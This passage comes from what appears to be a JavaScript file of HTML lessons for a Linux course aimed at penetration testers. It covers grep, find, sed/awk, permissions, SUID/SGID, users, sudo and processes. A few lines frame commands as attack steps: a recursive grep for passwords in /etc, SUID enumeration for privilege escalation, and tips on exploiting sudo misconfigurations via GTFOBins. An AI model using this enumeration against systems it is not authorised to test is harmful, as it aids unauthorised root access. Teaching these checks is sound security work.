<span class="comment"># Search recursively in all files in a directory</span>
<span class="command">grep -r "password" /etc/</span>

<span class="comment"># Show line numbers with results</span>
<span class="command">grep -n "root" /etc/passwd</span>

<span class="comment"># Show only filenames with matches</span>
<span class="command">grep -rl "TODO" ~/projects/</span>

<span class="comment"># Invert match — show lines that DON'T match</span>
<span class="command">grep -v "comment" config.txt</span>

<span class="comment"># Count matching lines</span>
<span class="command">grep -c "error" /var/log/syslog</span>

<span class="comment"># Use regular expressions (Extended)</span>
<span class="command">grep -E "^root|^admin" /etc/passwd</span>

<span class="comment"># Search for IP addresses (regex)</span>
<span class="command">grep -oE "[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}\\.[0-9]{1,3}" access.log</span>

<span class="comment"># Show context: 3 lines before and after match</span>
<span class="command">grep -B 3 -A 3 "critical" /var/log/syslog</span></pre></div></div>

<h2>find — Locating Files</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Find files by name</span>
<span class="command">find / -name "passwd" 2>/dev/null</span>

<span class="comment"># Find case-insensitive</span>
<span class="command">find /home -iname "*.jpg"</span>

<span class="comment"># Find by file type (f=file, d=directory, l=symlink)</span>
<span class="command">find /var -type f -name "*.log"</span>

<span class="comment"># Find files modified in the last 7 days</span>
<span class="command">find /home -mtime -7</span>

<span class="comment"># Find files larger than 100MB</span>
<span class="command">find / -size +100M 2>/dev/null</span>

<span class="comment"># Find files with specific permissions</span>
<span class="command">find / -perm -4000 2>/dev/null</span>
<span class="comment"># (finds SUID files — important for privilege escalation!)</span>

<span class="comment"># Find and execute a command on results</span>
<span class="command">find /tmp -name "*.bak" -exec rm {} \\;</span>

<span class="comment"># Find files owned by a specific user</span>
<span class="command">find / -user root -type f 2>/dev/null</span>

<span class="comment"># Find empty files and directories</span>
<span class="command">find /home -empty</span></pre></div></div>

<h2>sed & awk — Stream Editors</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># sed — Stream Editor: Find and replace</span>
<span class="command">sed 's/old/new/' file.txt</span>              <span class="comment"># Replace first occurrence per line</span>
<span class="command">sed 's/old/new/g' file.txt</span>             <span class="comment"># Replace ALL occurrences</span>
<span class="command">sed -i 's/old/new/g' file.txt</span>          <span class="comment"># Edit file in-place</span>
<span class="command">sed -n '5,10p' file.txt</span>                <span class="comment"># Print lines 5-10</span>
<span class="command">sed '/^#/d' config.txt</span>                 <span class="comment"># Delete comment lines</span>
<span class="command">sed '/^$/d' file.txt</span>                   <span class="comment"># Delete blank lines</span>

<span class="comment"># awk — Pattern scanning and processing</span>
<span class="command">awk '{print $1}' file.txt</span>              <span class="comment"># Print first column</span>
<span class="command">awk '{print $1, $3}' file.txt</span>          <span class="comment"># Print columns 1 and 3</span>
<span class="command">awk -F':' '{print $1}' /etc/passwd</span>     <span class="comment"># Use : as delimiter</span>
<span class="command">awk '/error/ {print}' logfile.txt</span>      <span class="comment"># Print lines with "error"</span>
<span class="command">awk 'NR==5,NR==10' file.txt</span>            <span class="comment"># Print lines 5-10</span>
<span class="command">awk '{print NR, $0}' file.txt</span>          <span class="comment"># Add line numbers</span></pre></div></div>

<h2>I/O Redirection & Pipes</h2>
<table class="command-table">
  <thead>
    <tr><th>Operator</th><th>Meaning</th><th>Example</th></tr>
  </thead>
  <tbody>
    <tr><td><code>></code></td><td>Redirect output (overwrite)</td><td><code>echo "hi" > file.txt</code></td></tr>
    <tr><td><code>>></code></td><td>Redirect output (append)</td><td><code>echo "more" >> file.txt</code></td></tr>
    <tr><td><code><</code></td><td>Redirect input</td><td><code>sort < unsorted.txt</code></td></tr>
    <tr><td><code>2></code></td><td>Redirect errors</td><td><code>find / -name x 2> /dev/null</code></td></tr>
    <tr><td><code>&></code></td><td>Redirect all output</td><td><code>cmd &> output.txt</code></td></tr>
    <tr><td><code>|</code></td><td>Pipe output to another command</td><td><code>cat log | grep error</code></td></tr>
    <tr><td><code>tee</code></td><td>Write to file AND screen</td><td><code>ls | tee listing.txt</code></td></tr>
  </tbody>
</table>

<div class="info-box note">
  <span class="icon">📘</span>
  <div class="content">
    <div class="title">Hacker Essential</div>
    <div class="text">Piping (<code>|</code>) is the backbone of Linux power-use. Chain commands together like <code>cat access.log | grep "404" | awk '{print $7}' | sort | uniq -c | sort -rn | head -20</code> to extract the top 20 URLs that returned 404 errors.</div>
  </div>
</div>
`
      },
      {
        id: 'l3-4',
        title: 'Sorting, Comparing & Transforming',
        duration: '10 min',
        difficulty: 'Intermediate',
        content: `
<h2>Sorting Data</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Sort lines alphabetically</span>
<span class="command">sort file.txt</span>

<span class="comment"># Sort in reverse order</span>
<span class="command">sort -r file.txt</span>

<span class="comment"># Sort numerically</span>
<span class="command">sort -n numbers.txt</span>

<span class="comment"># Sort by specific column (e.g., column 3, delimiter = :)</span>
<span class="command">sort -t: -k3 -n /etc/passwd</span>

<span class="comment"># Remove duplicate lines (input must be sorted)</span>
<span class="command">sort file.txt | uniq</span>

<span class="comment"># Count duplicate occurrences</span>
<span class="command">sort file.txt | uniq -c</span>

<span class="comment"># Show only duplicate lines</span>
<span class="command">sort file.txt | uniq -d</span>

<span class="comment"># Show only unique lines (no duplicates)</span>
<span class="command">sort file.txt | uniq -u</span></pre></div></div>

<h2>Comparing Files</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Compare two files line by line</span>
<span class="command">diff file1.txt file2.txt</span>

<span class="comment"># Unified diff format (easier to read)</span>
<span class="command">diff -u file1.txt file2.txt</span>

<span class="comment"># Side-by-side comparison</span>
<span class="command">diff -y file1.txt file2.txt</span>

<span class="comment"># Compare binary files</span>
<span class="command">cmp file1.bin file2.bin</span>

<span class="comment"># Show MD5 checksum</span>
<span class="command">md5sum file.iso</span>

<span class="comment"># Show SHA256 checksum</span>
<span class="command">sha256sum file.iso</span></pre></div></div>

<h2>Text Transformation</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Translate characters (lowercase to uppercase)</span>
<span class="command">echo "hello" | tr 'a-z' 'A-Z'</span>
<span class="output">HELLO</span>

<span class="comment"># Delete specific characters</span>
<span class="command">echo "he11o w0rld" | tr -d '0-9'</span>
<span class="output">heo wrld</span>

<span class="comment"># Squeeze repeated characters</span>
<span class="command">echo "hellooo" | tr -s 'o'</span>
<span class="output">hello</span>

<span class="comment"># Cut specific columns from text</span>
<span class="command">cut -d: -f1,3 /etc/passwd</span>            <span class="comment"># Username and UID</span>

<span class="comment"># Paste: merge lines from files</span>
<span class="command">paste file1.txt file2.txt</span>

<span class="comment"># Format output into columns</span>
<span class="command">mount | column -t</span></pre></div></div>
`
      },
      {
        id: 'l3-5',
        title: 'System Information & Hardware Diagnostics',
        duration: '12 min',
        difficulty: 'Beginner',
        content: `
<h2>System Information Commands</h2>
<p>As a system administrator or security professional, inspecting system hardware, kernel information, memory usage, and disk storage is a fundamental task. Linux provides a rich set of commands to audit your system's hardware and environment.</p>

<h2>Kernel & OS Details</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Print kernel name, version, and architecture</span>
<span class="command">uname -a</span>
<span class="output">Linux kali 6.6.9-amd64 #1 SMP PREEMPT_DYNAMIC x86_64 GNU/Linux</span>

<span class="comment"># Print kernel release version only</span>
<span class="command">uname -r</span>

<span class="comment"># Print machine architecture (x86_64, arm64, etc.)</span>
<span class="command">uname -m</span>

<span class="comment"># Detailed OS release information</span>
<span class="command">cat /etc/os-release</span>

<span class="comment"># Display system architecture & hostname details</span>
<span class="command">hostnamectl</span>

<span class="comment"># Show system uptime, logged in users, and load average</span>
<span class="command">uptime</span></pre></div></div>

<h2>Hardware & Resource Inspection</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># CPU Information (architecture, cores, threads, cache)</span>
<span class="command">lscpu</span>

<span class="comment"># Display total, used, and available RAM & Swap memory</span>
<span class="command">free -h</span>

<span class="comment"># List all block storage devices (hard drives, NVMe, USB drives)</span>
<span class="command">lsblk</span>
<span class="command">lsblk -f</span>                       <span class="comment"># Include filesystems & UUIDs</span>

<span class="comment"># Display disk space usage on mounted file systems</span>
<span class="command">df -h</span>

<span class="comment"># Estimate directory space usage</span>
<span class="command">du -sh /var/log</span>               <span class="comment"># Summary of directory size</span>
<span class="command">du -h --max-depth=1 /home</span>     <span class="comment"># Depth-1 folder breakdown</span>

<span class="comment"># List PCI devices (graphics cards, network cards, controllers)</span>
<span class="command">lspci</span>
<span class="command">lspci -v</span>                       <span class="comment"># Verbose hardware info</span>

<span class="comment"># List USB devices connected to system</span>
<span class="command">lsusb</span>

<span class="comment"># Comprehensive hardware list (requires root)</span>
<span class="command">sudo lshw -short</span>

<span class="comment"># BIOS, Motherboard & Hardware DMI details (requires root)</span>
<span class="command">sudo dmidecode -t system</span>
<span class="command">sudo dmidecode -t memory</span></pre></div></div>

<h2>Kernel Buffer & /proc Virtual Filesystem</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View kernel ring buffer messages (boot logs, hardware detection, errors)</span>
<span class="command">sudo dmesg | tail -n 20</span>
<span class="command">sudo dmesg | grep -i usb</span>      <span class="comment"># Filter USB events</span>

<span class="comment"># The /proc directory exposes kernel & hardware info as virtual files</span>
<span class="command">cat /proc/cpuinfo</span>              <span class="comment"># Detailed CPU info</span>
<span class="command">cat /proc/meminfo</span>              <span class="comment"># Detailed RAM/Swap info</span>
<span class="command">cat /proc/version</span>              <span class="comment"># Kernel version & build tools</span>
<span class="command">cat /proc/cmdline</span>              <span class="comment"># Kernel boot arguments</span>
<span class="command">cat /proc/partitions</span>           <span class="comment"># Disk partition table</span></pre></div></div>

<h2>Summary of System Info Commands</h2>
<table class="command-table">
  <thead><tr><th>Command</th><th>Purpose</th><th>Common Flags</th></tr></thead>
  <tbody>
    <tr><td><code>uname</code></td><td>Kernel & architecture info</td><td><code>-a</code> (all), <code>-r</code> (release)</td></tr>
    <tr><td><code>hostnamectl</code></td><td>System & OS hostname details</td><td>N/A</td></tr>
    <tr><td><code>lscpu</code></td><td>CPU specs & virtualization support</td><td>N/A</td></tr>
    <tr><td><code>free</code></td><td>RAM & Swap usage</td><td><code>-h</code> (human-readable), <code>-m</code> (MB)</td></tr>
    <tr><td><code>df</code></td><td>Disk space usage on filesystems</td><td><code>-h</code> (human-readable), <code>-T</code> (type)</td></tr>
    <tr><td><code>du</code></td><td>Folder size consumption</td><td><code>-sh</code> (summary), <code>--max-depth=1</code></td></tr>
    <tr><td><code>lsblk</code></td><td>List block storage devices & partitions</td><td><code>-f</code> (filesystem info)</td></tr>
    <tr><td><code>lspci</code> / <code>lsusb</code></td><td>List PCI & USB hardware devices</td><td><code>-v</code> (verbose)</td></tr>
    <tr><td><code>dmesg</code></td><td>Kernel boot & hardware log buffer</td><td><code>-T</code> (timestamps), <code>-l err</code></td></tr>
  </tbody>
</table>
`
      }
    ]
  },

  // ─── MODULE 4 ────────────────────────────────────────
  {
    id: 'm4',
    number: 4,
    title: 'File Permissions & Ownership',
    desc: 'Master Linux file permissions, ownership, and special permission bits crucial for security.',
    icon: '🔒',
    lessons: [
      {
        id: 'l4-1',
        title: 'Understanding Permissions',
        duration: '14 min',
        difficulty: 'Intermediate',
        content: `
<h2>Linux Permission Model</h2>
<p>Linux uses a robust permission system to control who can read, write, or execute files. Every file and directory has three sets of permissions for three categories of users.</p>

<h3>Permission Categories</h3>
<ul>
  <li><strong>Owner (u)</strong> — The user who owns the file</li>
  <li><strong>Group (g)</strong> — Users in the file's group</li>
  <li><strong>Others (o)</strong> — Everyone else on the system</li>
</ul>

<h3>Permission Types</h3>
<table class="command-table">
  <thead>
    <tr><th>Symbol</th><th>Numeric</th><th>Permission</th><th>On File</th><th>On Directory</th></tr>
  </thead>
  <tbody>
    <tr><td><code>r</code></td><td>4</td><td>Read</td><td>View file contents</td><td>List directory contents</td></tr>
    <tr><td><code>w</code></td><td>2</td><td>Write</td><td>Modify file</td><td>Create/delete files in directory</td></tr>
    <tr><td><code>x</code></td><td>1</td><td>Execute</td><td>Run as program</td><td>Access (cd into) directory</td></tr>
    <tr><td><code>-</code></td><td>0</td><td>None</td><td>No access</td><td>No access</td></tr>
  </tbody>
</table>

<h2>Reading Permission Strings</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="command">ls -la</span>
<span class="output">-rwxr-xr-- 1 kali kali 4096 Jun 15 10:30 script.sh</span>
<span class="output">drwxr-x--- 2 root root 4096 Jun 14 08:00 secure_folder</span>

<span class="comment"># Breaking down: -rwxr-xr--</span>
<span class="comment"># -    = file type (- file, d directory, l symlink)</span>
<span class="comment"># rwx  = Owner: read + write + execute</span>
<span class="comment"># r-x  = Group: read + execute</span>
<span class="comment"># r--  = Others: read only</span>

<span class="comment"># Numeric: rwx=7, r-x=5, r--=4 → 754</span></pre></div></div>

<h2>Common Permission Numbers</h2>
<table class="command-table">
  <thead>
    <tr><th>Numeric</th><th>Symbolic</th><th>Meaning</th><th>Use Case</th></tr>
  </thead>
  <tbody>
    <tr><td><code>777</code></td><td>rwxrwxrwx</td><td>Full access for everyone</td><td>⚠️ Avoid (insecure)</td></tr>
    <tr><td><code>755</code></td><td>rwxr-xr-x</td><td>Owner full, others read/execute</td><td>Programs, scripts</td></tr>
    <tr><td><code>700</code></td><td>rwx------</td><td>Owner only</td><td>Private scripts</td></tr>
    <tr><td><code>644</code></td><td>rw-r--r--</td><td>Owner read/write, others read</td><td>Config files, documents</td></tr>
    <tr><td><code>600</code></td><td>rw-------</td><td>Owner read/write only</td><td>SSH keys, passwords</td></tr>
    <tr><td><code>400</code></td><td>r--------</td><td>Owner read only</td><td>Read-only sensitive files</td></tr>
  </tbody>
</table>

<h2>chmod — Changing Permissions</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Numeric mode</span>
<span class="command">chmod 755 script.sh</span>          <span class="comment"># rwxr-xr-x</span>
<span class="command">chmod 600 private_key</span>        <span class="comment"># rw-------</span>
<span class="command">chmod 644 config.txt</span>         <span class="comment"># rw-r--r--</span>

<span class="comment"># Symbolic mode</span>
<span class="command">chmod u+x script.sh</span>          <span class="comment"># Add execute for owner</span>
<span class="command">chmod g+rw file.txt</span>          <span class="comment"># Add read+write for group</span>
<span class="command">chmod o-rwx secret.txt</span>       <span class="comment"># Remove all for others</span>
<span class="command">chmod a+r readme.txt</span>         <span class="comment"># Add read for all (a=all)</span>
<span class="command">chmod u=rwx,g=rx,o= file</span>    <span class="comment"># Set exact: 750</span>

<span class="comment"># Apply recursively to directory</span>
<span class="command">chmod -R 755 /var/www/html</span>

<span class="comment"># Make a file executable</span>
<span class="command">chmod +x deploy.sh</span></pre></div></div>

<h2>chown & chgrp — Changing Ownership</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Change file owner</span>
<span class="command">sudo chown kali file.txt</span>

<span class="comment"># Change owner and group</span>
<span class="command">sudo chown kali:hackers file.txt</span>

<span class="comment"># Change group only</span>
<span class="command">sudo chgrp developers project/</span>

<span class="comment"># Recursive ownership change</span>
<span class="command">sudo chown -R www-data:www-data /var/www/</span></pre></div></div>
`
      },
      {
        id: 'l4-2',
        title: 'Special Permissions (SUID, SGID, Sticky Bit)',
        duration: '12 min',
        difficulty: 'Intermediate',
        content: `
<h2>Special Permission Bits</h2>
<p>Beyond the standard read, write, and execute permissions, Linux has three special permission bits that are critical for security professionals to understand — especially for <strong>privilege escalation</strong> attacks.</p>

<h2>SUID — Set User ID</h2>
<p>When set on an executable, the file runs with the <strong>permissions of the file owner</strong> (usually root), not the user who runs it. This is a common target for privilege escalation.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Identify the SUID bit (lowercase 's' in owner execute position)</span>
<span class="output">-rwsr-xr-x 1 root root  63960 Feb  7 passwd</span>

<span class="comment"># Set SUID on a file</span>
<span class="command">chmod u+s program</span>
<span class="command">chmod 4755 program</span>

<span class="comment"># Remove SUID</span>
<span class="command">chmod u-s program</span>

<span class="comment"># 🔴 SECURITY: Find ALL SUID files on the system</span>
<span class="command">find / -perm -4000 -type f 2>/dev/null</span>

<span class="comment"># Common SUID binaries (legitimate)</span>
<span class="output">/usr/bin/passwd    — Allows users to change passwords</span>
<span class="output">/usr/bin/sudo      — Runs commands as root</span>
<span class="output">/usr/bin/su        — Switch user</span>
<span class="output">/usr/bin/ping      — Network diagnostic</span></pre></div></div>

<div class="info-box danger">
  <span class="icon">🔴</span>
  <div class="content">
    <div class="title">Privilege Escalation Vector</div>
    <div class="text">SUID binaries are one of the first things penetration testers check. If a SUID binary has a vulnerability or allows shell access, an attacker can gain root privileges. Check <strong>GTFOBins</strong> for exploitable SUID binaries.</div>
  </div>
</div>

<h2>SGID — Set Group ID</h2>
<p>When set on a file, it runs with the group's permissions. When set on a directory, files created inside inherit the directory's group.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Identify SGID (lowercase 's' in group execute position)</span>
<span class="output">-rwxr-sr-x 1 root shadow 23264 Feb  7 expiry</span>

<span class="comment"># Set SGID on a directory</span>
<span class="command">chmod g+s shared_folder/</span>
<span class="command">chmod 2775 shared_folder/</span>

<span class="comment"># Find all SGID files</span>
<span class="command">find / -perm -2000 -type f 2>/dev/null</span></pre></div></div>

<h2>Sticky Bit</h2>
<p>When set on a directory, only the file owner, directory owner, or root can delete files within it. The classic example is <code>/tmp</code>.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Identify Sticky Bit (lowercase 't' in others execute position)</span>
<span class="output">drwxrwxrwt 14 root root 4096 Jun 15 /tmp</span>

<span class="comment"># Set Sticky Bit</span>
<span class="command">chmod +t shared_folder/</span>
<span class="command">chmod 1777 shared_folder/</span>

<span class="comment"># Find directories with Sticky Bit</span>
<span class="command">find / -perm -1000 -type d 2>/dev/null</span></pre></div></div>

<h2>Special Permissions Summary</h2>
<table class="command-table">
  <thead>
    <tr><th>Bit</th><th>Numeric</th><th>On File</th><th>On Directory</th><th>Symbol</th></tr>
  </thead>
  <tbody>
    <tr><td>SUID</td><td>4</td><td>Execute as file owner</td><td>No effect</td><td><code>rws</code></td></tr>
    <tr><td>SGID</td><td>2</td><td>Execute as file group</td><td>New files inherit group</td><td><code>r-s</code></td></tr>
    <tr><td>Sticky</td><td>1</td><td>No effect</td><td>Only owner can delete</td><td><code>r-t</code></td></tr>
  </tbody>
</table>
`
      }
    ]
  },

  // ─── MODULE 5 ────────────────────────────────────────
  {
    id: 'm5',
    number: 5,
    title: 'Users, Groups & Privileges',
    desc: 'Manage users, groups, and learn how privilege escalation works on Linux systems.',
    icon: '👥',
    lessons: [
      {
        id: 'l5-1',
        title: 'User Management',
        duration: '12 min',
        difficulty: 'Intermediate',
        content: `
<h2>Understanding Linux Users</h2>
<p>Linux is a multi-user operating system. Each user has a unique <strong>UID</strong> (User ID), belongs to at least one group, and has a home directory and login shell.</p>

<h2>Key User Files</h2>
<table class="command-table">
  <thead><tr><th>File</th><th>Contents</th></tr></thead>
  <tbody>
    <tr><td><code>/etc/passwd</code></td><td>User accounts (username, UID, GID, home, shell)</td></tr>
    <tr><td><code>/etc/shadow</code></td><td>Encrypted passwords and password policies</td></tr>
    <tr><td><code>/etc/group</code></td><td>Group definitions and memberships</td></tr>
    <tr><td><code>/etc/sudoers</code></td><td>Sudo privileges configuration</td></tr>
  </tbody>
</table>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View current user</span>
<span class="command">whoami</span>
<span class="output">kali</span>

<span class="comment"># View user ID and group memberships</span>
<span class="command">id</span>
<span class="output">uid=1000(kali) gid=1000(kali) groups=1000(kali),27(sudo)</span>

<span class="comment"># View all users (from /etc/passwd)</span>
<span class="command">cat /etc/passwd</span>
<span class="comment"># Format: username:password:UID:GID:info:home:shell</span>
<span class="output">root:x:0:0:root:/root:/bin/bash</span>
<span class="output">kali:x:1000:1000:Kali,,,:/home/kali:/bin/zsh</span>

<span class="comment"># Add a new user</span>
<span class="command">sudo useradd -m -s /bin/bash -G sudo newuser</span>
<span class="comment"># -m = create home directory</span>
<span class="comment"># -s = set login shell</span>
<span class="comment"># -G = add to additional groups</span>

<span class="comment"># Set password for the user</span>
<span class="command">sudo passwd newuser</span>

<span class="comment"># Modify an existing user</span>
<span class="command">sudo usermod -aG sudo username</span>     <span class="comment"># Add to sudo group</span>
<span class="command">sudo usermod -s /bin/zsh username</span>   <span class="comment"># Change shell</span>
<span class="command">sudo usermod -L username</span>            <span class="comment"># Lock account</span>
<span class="command">sudo usermod -U username</span>            <span class="comment"># Unlock account</span>

<span class="comment"># Delete a user</span>
<span class="command">sudo userdel username</span>               <span class="comment"># Keep home directory</span>
<span class="command">sudo userdel -r username</span>            <span class="comment"># Delete home directory too</span>

<span class="comment"># Switch to another user</span>
<span class="command">su - username</span>

<span class="comment"># Switch to root</span>
<span class="command">sudo su -</span>

<span class="comment"># View who is logged in</span>
<span class="command">who</span>
<span class="command">w</span>

<span class="comment"># View login history</span>
<span class="command">last</span></pre></div></div>

<h2>sudo — Superuser Do</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Run a command as root</span>
<span class="command">sudo apt update</span>

<span class="comment"># Run a command as a different user</span>
<span class="command">sudo -u www-data whoami</span>

<span class="comment"># Open a root shell</span>
<span class="command">sudo -i</span>

<span class="comment"># Edit the sudoers file safely</span>
<span class="command">sudo visudo</span>

<span class="comment"># Check what commands you can run with sudo</span>
<span class="command">sudo -l</span>

<span class="comment"># 🔴 SECURITY: Check for sudo misconfigurations</span>
<span class="comment"># If "sudo -l" shows (ALL) NOPASSWD: ALL, it's game over</span></pre></div></div>

<div class="info-box warning">
  <span class="icon">⚠️</span>
  <div class="content">
    <div class="title">Privilege Escalation</div>
    <div class="text">Always check <code>sudo -l</code> during penetration tests. Misconfigured sudo permissions (like allowing a user to run vim, python, or less as root) can be exploited for privilege escalation. Visit <strong>GTFOBins.github.io</strong> for a database of exploitable binaries.</div>
  </div>
</div>
`
      },
      {
        id: 'l5-2',
        title: 'Group Management',
        duration: '8 min',
        difficulty: 'Intermediate',
        content: `
<h2>Linux Groups</h2>
<p>Groups allow you to organize users and control access to files and resources collectively. Every user belongs to at least one group (their primary group) and can be a member of additional supplementary groups.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># View your group memberships</span>
<span class="command">groups</span>
<span class="output">kali sudo wireshark</span>

<span class="comment"># View all groups</span>
<span class="command">cat /etc/group</span>

<span class="comment"># Create a new group</span>
<span class="command">sudo groupadd developers</span>

<span class="comment"># Add a user to a group</span>
<span class="command">sudo usermod -aG developers kali</span>
<span class="comment"># IMPORTANT: -a means APPEND. Without it, the user is removed from other groups!</span>

<span class="comment"># Remove a user from a group</span>
<span class="command">sudo gpasswd -d kali developers</span>

<span class="comment"># Delete a group</span>
<span class="command">sudo groupdel developers</span>

<span class="comment"># Change a user's primary group</span>
<span class="command">sudo usermod -g newgroup username</span>

<span class="comment"># View group members</span>
<span class="command">getent group sudo</span>
<span class="output">sudo:x:27:kali</span></pre></div></div>

<h2>Important Default Groups</h2>
<table class="command-table">
  <thead><tr><th>Group</th><th>Purpose</th></tr></thead>
  <tbody>
    <tr><td><code>sudo</code> / <code>wheel</code></td><td>Users who can run sudo commands</td></tr>
    <tr><td><code>root</code></td><td>The root user's group (GID 0)</td></tr>
    <tr><td><code>www-data</code></td><td>Web server user group</td></tr>
    <tr><td><code>adm</code></td><td>Log viewing privileges</td></tr>
    <tr><td><code>shadow</code></td><td>Can read /etc/shadow</td></tr>
    <tr><td><code>docker</code></td><td>Docker container management</td></tr>
    <tr><td><code>wireshark</code></td><td>Packet capture privileges</td></tr>
  </tbody>
</table>
`
      }
    ]
  },

  // ─── MODULE 6 ────────────────────────────────────────
  {
    id: 'm6',
    number: 6,
    title: 'Process & Service Management',
    desc: 'Monitor, control, and manage processes, services, and system resources.',
    icon: '⚙️',
    lessons: [
      {
        id: 'l6-1',
        title: 'Process Monitoring & Control',
        duration: '14 min',
        difficulty: 'Intermediate',
        content: `
<h2>Understanding Processes</h2>
<p>A process is an instance of a running program. Every command you run creates a process with a unique <strong>PID</strong> (Process ID). Understanding processes is crucial for system administration and for hackers who need to manage tools, kill hanging sessions, or run background operations.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># List all running processes</span>
<span class="command">ps aux</span>
<span class="comment"># a = all users, u = user format, x = include without tty</span>

<span class="comment"># Process tree (hierarchical view)</span>
<span class="command">ps auxf</span>
<span class="command">pstree</span>

<span class="comment"># Find a specific process</span>
<span class="command">ps aux | grep nginx</span>

<span class="comment"># Real-time process monitor</span>
<span class="command">top</span>
<span class="comment"># Inside top: press 'q' to quit, 'k' to kill, 'M' to sort by memory</span>

<span class="comment"># Better alternative: htop (interactive)</span>
<span class="command">htop</span>

<span class="comment"># Kill a process by PID</span>
<span class="command">kill 1234</span>                  <span class="comment"># Graceful termination (SIGTERM)</span>
<span class="command">kill -9 1234</span>               <span class="comment"># Force kill (SIGKILL)</span>
<span class="command">kill -STOP 1234</span>            <span class="comment"># Pause process</span>
<span class="command">kill -CONT 1234</span>            <span class="comment"># Resume process</span>

<span class="comment"># Kill a process by name</span>
<span class="command">killall firefox</span>
<span class="command">pkill -f "python script.py"</span>

<span class="comment"># Background & Foreground</span>
<span class="command">nmap -sS target &</span>           <span class="comment"># Run in background (& at end)</span>
<span class="command">jobs</span>                        <span class="comment"># List background jobs</span>
<span class="command">fg %1</span>                       <span class="comment"># Bring job 1 to foreground</span>
<span class="command">bg %1</span>                       <span class="comment"># Send job 1 to background</span>

<span class="comment"># Run a command that survives terminal close</span>
<span class="command">nohup ./long-scan.sh &</span>
<span class="command">disown %1</span>

<span class="comment"># View process using a specific port</span>
<span class="command">sudo lsof -i :80</span>
<span class="command">sudo ss -tlnp | grep :80</span></pre></div></div>

<h2>Signal Types</h2>
<table class="command-table">
  <thead><tr><th>Signal</th><th>Number</th><th>Action</th></tr></thead>
  <tbody>
    <tr><td><code>SIGTERM</code></td><td>15</td><td>Graceful termination (default)</td></tr>
    <tr><td><code>SIGKILL</code></td><td>9</td><td>Force kill (cannot be caught)</td></tr>
    <tr><td><code>SIGSTOP</code></td><td>19</td><td>Pause process</td></tr>
